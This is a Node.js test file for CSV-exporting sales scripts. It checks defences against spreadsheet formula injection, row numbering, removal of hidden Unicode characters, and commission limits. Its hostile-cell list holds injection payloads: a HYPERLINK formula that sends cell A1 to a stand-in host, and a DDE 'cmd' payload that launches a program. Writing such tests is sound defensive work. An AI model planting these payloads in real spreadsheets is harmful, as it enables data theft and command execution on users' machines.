// Ported from the tests of GTM Agent Skills 0.7.0. Only the paths differ, and the
// two tests of that project's README, SECURITY.md and SKILL.md files are left out:
// those documents are not copied. The plugin's own documents are held in plugin.test.js.
// Fixes from the 0.7.0 review, at the level of the scripts and the shared
// helpers. The shared logic itself is covered in shared-logic.test.js.
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");

const root = path.join(__dirname, "..", "..");
const skillsDir = path.join(root, "skills");
const script = (skill, file) => require(path.join(skillsDir, skill, "scripts", file));
const csv = script("pipeline-hygiene", "csv.js");
const c = script("pipeline-hygiene", "common.js");
const read = (...parts) => fs.readFileSync(path.join(root, ...parts), "utf8");

function runOf(skill, file) {
  const { run } = script(skill, file);
  return (...argv) => {
    const out = [];
    const err = [];
    const code = run(argv, { out: (line) => out.push(line), err: (line) => err.push(line) });
    return { code, out: out.join("\n"), err: err.join("\n") };
  };
}
const commission = runOf("sales-commission", "commission.js");
const diff = runOf("snapshot-diff", "diff.js");
const renewals = runOf("renewal-calendar", "renewals.js");

function tempDir(t) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "gtm-review-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  return dir;
}

function write(dir, name, value) {
  const file = path.join(dir, name);
  fs.writeFileSync(file, typeof value === "string" ? value : JSON.stringify(value));
  return file;
}

const TAB = "\t";
const TAGS = "\u{e0001}\u{e0049}\u{e0067}\u{e007f}";
const ZERO = "\u200b\u200c\u200d\u2060\u2061\u2064\u00ad";
const HIDDEN = /[\u00ad\u200b-\u200f\u2060-\u2064\ufeff\u{e0000}-\u{e007f}]/u;

// ---- A saved CSV in a spreadsheet program that splits on semicolons or tabs ----

test("a saved cell with a semicolon, a tab or a pipe is quoted", () => {
  assert.equal(csv.serialize([["a;b", `a${TAB}b`, "a|b", "plain", "a b"]]), `"a;b","a${TAB}b","a|b",plain,a b`);
});

// A saved file is checked the way a spreadsheet program could read it: split
// on a comma, a semicolon, a tab or a pipe, by a reader that follows quotes
// and by one that does not, with every line break starting a new row.
const SEPARATORS = [",", ";", TAB, "|"];

function naiveFields(text, separator) {
  return text.split(/\r\n|\r|\n/).flatMap((line) => line.split(separator));
}

// A field that opens with a quote runs to its closing quote, and whatever
// follows up to the next separator or line break is added to it.
function quoteAwareFields(text, separator) {
  const fields = [];
  let index = 0;
  while (index <= text.length) {
    let field = "";
    if (text[index] === '"') {
      index++;
      while (index < text.length) {
        if (text[index] === '"' && text[index + 1] === '"') {
          field += '"';
          index += 2;
        } else if (text[index] === '"') {
          index++;
          break;
        } else field += text[index++];
      }
    }
    while (index < text.length && text[index] !== separator && text[index] !== "\n" && text[index] !== "\r") field += text[index++];
    fields.push(field);
    if (text[index] === "\r" && text[index + 1] === "\n") index++;
    index++;
  }
  return fields;
}

// True for a field a spreadsheet program could run: after any spaces and
// quotes it starts with a formula character and is not a plain signed number
// or a phone number.
function couldRun(field) {
  const body = field.replace(/^[\s"]+/, "").replace(/[\s"]+$/, "");
  return /^[=+\-@]/.test(body) && !/^[+-]\d[\d,]*(\.\d+)?$/.test(body) && !/^\+\d[\d\s().-]*$/.test(body);
}

function assertNothingRuns(text, label) {
  SEPARATORS.forEach((separator) => {
    [naiveFields, quoteAwareFields].forEach((split) => {
      split(text, separator).forEach((field) => {
        assert.equal(couldRun(field), false, `${label}: split on ${JSON.stringify(separator)} by ${split.name}, the field ${JSON.stringify(field)} could run`);
      });
    });
  });
}

const HOSTILE_CELLS = [
  'Acme;=HYPERLINK("http://x.example/"&A1;"open");z',
  "x;=cmd|'/C calc'!A0",
  `x${TAB}=1+1`,
  "x|=1+1|z",
  "two lines\n=1+1;",
  "two lines\r\n@sum",
  "old style\r-cmd",
  " =1+1",
  `${TAB}=1+1`,
  "  @sum;  +cmd",
  "a,=1+1",
  'a;"=1+1"',
  'a|" =1+1',
  `a;${TAB}-c`,
  `+1 555${TAB}-2-3`,
  "-40;=x",
  "=1+1",
  "-1+1",
  "a;b;=c|@d,+e",
];

test("the check itself sees a formula after each separator and after a line break", () => {
  // Saved bare, each of these would run, so the check has to find them.
  [`a,b;=1+1`, `a,"b;=1+1"`, `a,x${TAB}=1+1`, "a,x|=1+1", 'a,"x\n=1+1"', "a, =1+1", 'a,"b;""=1+1"""'].forEach((text) => {
    assert.throws(() => assertNothingRuns(text, "bare"), /could run/, JSON.stringify(text));
  });
  ["a,b;c", "a,-40,+1 555 010 0199", `a,"x;'=1+1"`, "a,'=1+1"].forEach((text) => assertNothingRuns(text, "safe"));
});

test("no part of a saved cell can start a formula, whatever the saved file is split on", () => {
  HOSTILE_CELLS.forEach((cell) => {
    // The cell is never the first of its line, and never the last.
    const text = csv.serialize([["Row", "Name", "Note"], [2, cell, "ok"], [3, "plain", cell]]) + "\r\n";
    assertNothingRuns(text, JSON.stringify(cell));
    // Read by the rules it is still one cell, with its marks in it.
    const back = csv.parse(text);
    assert.equal(back.rows.length, 2, JSON.stringify(cell));
    assert.equal(back.rows[0][1], csv.safeCell(cell));
  });
  // The mark goes before each part that could run, and nowhere else.
  assert.equal(csv.safeCell("x;=cmd"), "x;'=cmd");
  assert.equal(csv.safeCell(`x${TAB}=1+1`), `x${TAB}'=1+1`);
  assert.equal(csv.safeCell("x|=1+1|z"), "x|'=1+1|z");
  assert.equal(csv.safeCell("two lines\n=1+1;"), "two lines\n'=1+1;");
  assert.equal(csv.safeCell(" =1+1"), "' =1+1");
  assert.equal(csv.safeCell("a; =c"), "a;' =c");
  assert.equal(csv.safeCell("a,=1+1"), "a,'=1+1");
  assert.equal(csv.safeCell('a;"=1+1"'), `a;'"=1+1"`);
  assert.equal(csv.safeCell("=a;=b"), "'=a;'=b");
  assert.equal(csv.safeCell(`${TAB}=1+1`), `'${TAB}'=1+1`);
  assert.equal(csv.safeCell(`+1 555${TAB}-2-3`), `'+1 555${TAB}'-2-3`);
  // A signed number or a phone number inside a longer cell is a part like any other.
  assert.equal(csv.safeCell("a;-40"), "a;'-40");
  assert.equal(csv.safeCell("a; -40"), "a;' -40");
  assert.equal(csv.safeCell("a;+1 555 010 0199"), "a;'+1 555 010 0199");
  assert.equal(csv.safeCell("1|-2|+3.5"), "1|'-2|'+3.5");
  assert.equal(csv.safeCell("+1 555\n-2-3"), "'+1 555\n'-2-3");
  assert.equal(csv.serialize([["n", "x;=cmd|'/C calc'!A0"]]), `n,"x;'=cmd|'/C calc'!A0"`);
  // A cell with nothing to run is left as it is: text, and a cell that is a plain signed number or a phone number as a whole.
  ["a;b", "a; b", `a${TAB}b`, "-40", "+0.5", "+1 555 010 0199", "+1 (555) 010-0199", "x-1;y=2", "a|b", "red; green; blue", "-1,250.50", "Smith, Ana", "a\nb", "1|2|3.5"].forEach((value) => assert.equal(csv.safeCell(value), value, JSON.stringify(value)));
});

test("a file saved by a real script holds nothing a spreadsheet program could run, whatever it is split on", (t) => {
  const dir = tempDir(t);
  const quoted = (value) => '"' + value.replace(/"/g, '""') + '"';
  // The deal name is the third column of the input and the fourth of the saved file.
  const deals = write(dir, "deals.csv", "Rep,Amount,Deal,Notes\n" + HOSTILE_CELLS.map((cell) => `Ana Okafor,100,${quoted(cell)},${quoted(cell)}`).join("\n") + "\n");
  const out = path.join(dir, "out.csv");
  const result = commission(deals, "--plan", path.join(skillsDir, "sales-commission", "sample", "plan.json"), "--out", out);
  assert.equal(result.code, 0, result.err);
  const text = fs.readFileSync(out, "utf8");
  assertNothingRuns(text, "commission.js --out");
  const saved = csv.parse(text);
  assert.equal(saved.rows.length, HOSTILE_CELLS.length);
  assert.equal(saved.rows[0][3], `Acme;'=HYPERLINK("http://x.example/"&A1;"open");z`);
  assert.match(text, /^2,Ana Okafor,100,"Acme;'=HYPERLINK\(""http:\/\/x\.example\/""&A1;""open""\);z",/m);
  // A renewal file saved by another script is held to the same check.
  const accounts = write(dir, "accounts.csv", "Account,Renewal Date,Amount,Notes\n" + HOSTILE_CELLS.map((cell) => `${quoted(cell)},2027-03-01,10,${quoted(cell)}`).join("\n") + "\n");
  const calendar = path.join(dir, "calendar.csv");
  const second = renewals(accounts, "--today", "2027-01-01", "--out", calendar);
  assert.equal(second.code, 0, second.err);
  assertNothingRuns(fs.readFileSync(calendar, "utf8"), "renewals.js --out");
});

// ---- Row numbers are the rows of the file ----

test("csv.parse gives each record its row in the file, counting blank rows", () => {
  const parsed = csv.parse('\n\nName,Note\n\nA,1\n , \n"two\nlines",2\r\n\r\nB,3');
  assert.deepEqual(parsed.rows, [["A", "1"], ["two\nlines", "2"], ["B", "3"]]);
  assert.equal(parsed.headerRow, 3);
  assert.deepEqual(parsed.rowNumbers, [5, 7, 9]);
  const plain = csv.parse("a,b\n1,2\n3,4\n");
  assert.deepEqual([plain.headerRow, plain.rowNumbers], [1, [2, 3]]);
  const cut = csv.parse("a\n\n1\n2\n3\n", { maxRows: 2 });
  assert.deepEqual([cut.truncated, cut.rows.length, cut.rowNumbers], [true, 2, [3, 4]]);
  const table = c.parseTable("x.csv", "a,b\n\n1,2\n");
  assert.deepEqual(table.rowNumbers, [3]);
  assert.equal(c.rowNumber(table, 0), 3);
  assert.equal(c.rowNumber({ headers: ["a"], rows: [["1"], ["2"]] }, 1), 3);
});

test("no script works a row number out from a position in the list of records", () => {
  fs.readdirSync(skillsDir).forEach((skill) => {
    const dir = path.join(skillsDir, skill, "scripts");
    if (!fs.existsSync(dir)) return;
    fs.readdirSync(dir).filter((file) => file.endsWith(".js") && file !== "csv.js").forEach((file) => {
      const code = fs.readFileSync(path.join(dir, file), "utf8").split("\n").filter((line) => !/data\.rowNumbers\[|table\.rowNumbers\[/.test(line)).join("\n");
      assert.doesNotMatch(code, /\b(index|position|rowIndex|member|afterIndex|beforeIndex|i)\s*\+\s*2\b(?!\s*[)\]]\s*\/)/, `${skill}/${file}`);
      assert.doesNotMatch(code, /\brow\s*-\s*2\b/, `${skill}/${file}`);
    });
  });
});

test("commission.js, diff.js and renewals.js name a row by its row in the file when the file has blank rows", (t) => {
  const dir = tempDir(t);
  const plan = write(dir, "plan.json", { base_rate: 10, reps: [{ name: "A", quota: 1000 }] });
  const deals = write(dir, "deals.csv", "rep,amount\n\nA,10\n\n\nA,x\nA,5\n");
  const paid = commission(deals, "--plan", plan, "--out", path.join(dir, "out.csv"));
  assert.equal(paid.code, 0, paid.err);
  assert.ok(paid.out.split("\n").includes("  row 6: the amount is not a number that can be read"), paid.out);
  assert.deepEqual(csv.parse(fs.readFileSync(path.join(dir, "out.csv"), "utf8")).rows, [["3", "A", "10", "10", "Bookings"], ["6", "A", "x", "", "Left out: the amount is not a number that can be read"], ["7", "A", "5", "5", "Bookings"]]);

  const before = write(dir, "before.csv", "ID,Stage\n\na1,Open\na2,Open\n\n,x\n");
  const after = write(dir, "after.csv", "ID,Stage\na1,Won\n\n\na3,Open\n,y\n");
  const compared = diff(after, "--before", before, "--out", path.join(dir, "diff.csv"));
  assert.equal(compared.code, 0, compared.err);
  const lines = compared.out.split("\n");
  ["  a1  row 3, row 2", "  a3  row 5  Open", "  a2  row 4  Open", "  Older file, row 6", "  Newer file, row 6"].forEach((line) => assert.ok(lines.includes(line), `${line}\n${compared.out}`));
  assert.deepEqual(csv.parse(fs.readFileSync(path.join(dir, "diff.csv"), "utf8")).rows, [["Added", "a3", "", "", "", "", "5"], ["Removed", "a2", "", "", "", "4", ""], ["Changed", "a1", "Stage", "Open", "Won", "3", "2"]]);

  const accounts = write(dir, "renewals.csv", "Account,Renewal Date\n\nAlder,2027-02-20\n\nBirch,\nCedar,soon\n");
  const laid = renewals(accounts, "--today", "2027-02-15", "--out", path.join(dir, "renewals-out.csv"));
  assert.equal(laid.code, 0, laid.err);
  assert.ok(laid.out.includes("  row 3  2027-02-20  5 days  Alder"), laid.out);
  assert.ok(laid.out.includes("No renewal date: 1 row, left out. Row 5."));
  assert.ok(laid.out.includes("Could not read the renewal date: 1 row, left out. Row 6."));
  assert.deepEqual(csv.parse(fs.readFileSync(path.join(dir, "renewals-out.csv"), "utf8")).rows.map((row) => row[0]), ["3", "5", "6"]);
});

test("every script that names rows uses the rows of the file", (t) => {
  const dir = tempDir(t);
  // One script from each family that lists rows or saves a Row column.
  const leads = write(dir, "leads.csv", "Created,First Response,Owner\n\n2026-12-01 09:00,2026-12-01 09:30,Ana\n\n2026-12-01 10:00,,Ben\n");
  const speed = runOf("speed-to-lead-audit", "response-times.js")(leads, "--out", path.join(dir, "speed.csv"));
  assert.equal(speed.code, 0, speed.err);
  assert.deepEqual(csv.parse(fs.readFileSync(path.join(dir, "speed.csv"), "utf8")).rows.map((row) => row[0]), ["3", "5"]);
  assert.match(speed.out, /row 5 /);
  const links = write(dir, "links.csv", "URL\n\nhttps://example.com/?utm_source=a\n\nhttps://example.com/\n");
  const utm = runOf("utm-audit", "utm.js")(links);
  assert.equal(utm.code, 0, utm.err);
  assert.match(utm.out, /row 3 /);
  assert.match(utm.out, /row 5 /);
  const deals = write(dir, "open.csv", "Name,Stage,Amount,Close Date,Last Activity,Next Step,Owner\n\nAlder,Proposal,,2026-01-01,2026-01-01,,Ana\n\nBirch,Proposal,,2026-01-01,2026-01-01,,Ana\n");
  const hygiene = runOf("pipeline-hygiene", "pipeline.js")(deals, "--today", "2026-12-01");
  assert.equal(hygiene.code, 0, hygiene.err);
  assert.match(hygiene.out, /row 3 /);
  assert.match(hygiene.out, /row 5 /);
  assert.doesNotMatch(hygiene.out, /row 2 /);
});

// ---- The record ID column of the older file ----

test("diff.js finds the older file's ID column by the newer file's header text, also when the header is all digits", (t) => {
  const dir = tempDir(t);
  const before = write(dir, "before.csv", "7,name\na,x\n");
  const after = write(dir, "after.csv", "7,name\na,y\n");
  const result = diff(after, "--before", before, "--id", "1");
  assert.equal(result.code, 0, result.err);
  assert.ok(result.out.split("\n").includes("Columns used: 7 (record ID)"));
  assert.ok(result.out.split("\n").includes('    name: "x" became "y"'));
  // The header is matched as text: a file whose seventh column is something else is not taken for it.
  const wide = write(dir, "wide.csv", "a,b,c,d,e,f,g,7\n1,2,3,4,5,6,x,a\n");
  const moved = diff(after, "--before", wide, "--id", "1", "--json");
  assert.equal(moved.code, 0, moved.err);
  assert.equal(JSON.parse(moved.out).idColumn.olderFile, "7");
  // A position is still a position for a value that was typed.
  const typed = diff(after, "--before", before, "--id", "1", "--before-id", "1");
  assert.equal(typed.code, 0, typed.err);
  const missing = write(dir, "missing.csv", "key,name\na,x\n");
  const none = diff(after, "--before", missing, "--id", "1");
  assert.equal(none.code, 2);
  assert.match(none.err, /^The older file has no column called 7\. Name its record ID column with --before-id\./);
});

test("--before-id none and --id none are refused in plain words", (t) => {
  const dir = tempDir(t);
  const before = write(dir, "before.csv", "id,name\na,x\n");
  const after = write(dir, "after.csv", "id,name\na,y\n");
  const result = diff(after, "--before", before, "--before-id", "none");
  assert.equal(result.code, 2);
  assert.equal(result.err, "--before-id needs a column: the header or the position of the older file's record ID column. Two files cannot be compared without one, so it cannot be none.");
  const newer = diff(after, "--before", before, "--id", "none");
  assert.equal(newer.code, 2);
  assert.equal(newer.err, "--id needs a column: the header or the position of the record ID column. Two files cannot be compared without one, so it cannot be none.");
});

// ---- Hidden characters ----

test("show and --json take hidden characters out of what is printed", () => {
  assert.equal(c.show(`a${TAGS}b${ZERO}c`), "abc");
  assert.equal(c.show(`a${TAGS}b${ZERO}c`, 3), "abc");
  assert.equal(c.show("x\u2066y\u2069z\u200fq\u061cr\u200es\ufefft"), "x y z q r s t");
  assert.equal(c.show("\u001b[2Jx"), "[2Jx");
  const json = c.toJson({ text: `a${TAGS}b${ZERO}c\u200f\u061c\ufeff` });
  assert.doesNotMatch(json, HIDDEN);
  assert.doesNotMatch(json, /\u061c/);
  assert.deepEqual(JSON.parse(json), { text: `a${TAGS}b${ZERO}c\u200f\u061c\ufeff` });
});

test("a script prints no hidden character from a file, a file name or an argument", (t) => {
  const dir = tempDir(t);
  const before = write(dir, "before.csv", `ID,Na${TAGS}me\na${ZERO}1,x\nb${TAGS}2,gone\n`);
  const after = write(dir, `af${ZERO}ter.csv`, `ID,Na${TAGS}me\na${ZERO}1,y${TAGS}${ZERO}\n`);
  [diff(after, "--before", before), diff(after, "--before", before, "--json"), diff(after, "--before", before, "--id", `no${TAGS}pe`)].forEach((result) => {
    assert.doesNotMatch(result.out, HIDDEN);
    assert.doesNotMatch(result.err, HIDDEN);
  });
  const plan = write(dir, "plan.json", { name: `Pl${TAGS}an`, base_rate: 10, reps: [{ name: `A${ZERO}na`, quota: 1000 }] });
  const deals = write(dir, "deals.csv", `rep,amount\nAna,10\nZ${TAGS}ed,5\n`);
  const paid = commission(deals, "--plan", plan);
  assert.equal(paid.code, 0, paid.err);
  assert.doesNotMatch(paid.out, HIDDEN);
  assert.match(paid.out, /^Ana\s+\$1,000\s+\$10/m);
});

// ---- A commission too large to hold exactly ----

test("commission.js refuses a plan and deals whose commission cannot be held exactly", (t) => {
  const dir = tempDir(t);
  const plan = write(dir, "plan.json", { on_target_commission: 1000000000000, reps: [{ name: "Rep", quota: 0.01 }] });
  const deals = write(dir, "deals.csv", "rep,amount\nRep,999999999999.99\n");
  [[], ["--json"]].forEach((extra) => {
    const result = commission(deals, "--plan", plan, ...extra);
    assert.equal(result.code, 2);
    assert.equal(result.out, "");
    assert.equal(result.err, "The commission of Rep is too large to give exactly. It passes 50,000,000,000,000.00. Check the quota, the on-target commission and the deal amounts.");
  });
  const small = write(dir, "small.csv", "rep,amount\nRep,0.01\n");
  const rate = commission(small, "--plan", plan, "--json");
  assert.equal(rate.code, 2);
  assert.match(rate.err, /too large to give exactly/);
});

test("commission.js lets tier 1 leave its from out, and reads it as 0", (t) => {
  const dir = tempDir(t);
  const deals = write(dir, "deals.csv", "rep,amount\nA,1500\n");
  const terms = (first) => ({ base_rate: 10, tiers_pay: "marginal", tiers: [first, { from: 100, multiplier: 2 }], reps: [{ name: "A", quota: 1000 }] });
  const without = commission(deals, "--plan", write(dir, "without.json", terms({ multiplier: 1 })), "--json");
  const withFrom = commission(deals, "--plan", write(dir, "with.json", terms({ from: 0, multiplier: 1 })), "--json");
  assert.equal(without.code, 0, without.err);
  assert.deepEqual(JSON.parse(without.out).reps, JSON.parse(withFrom.out).reps);
  assert.equal(JSON.parse(without.out).tiers[0].fromPercent, 0);
});
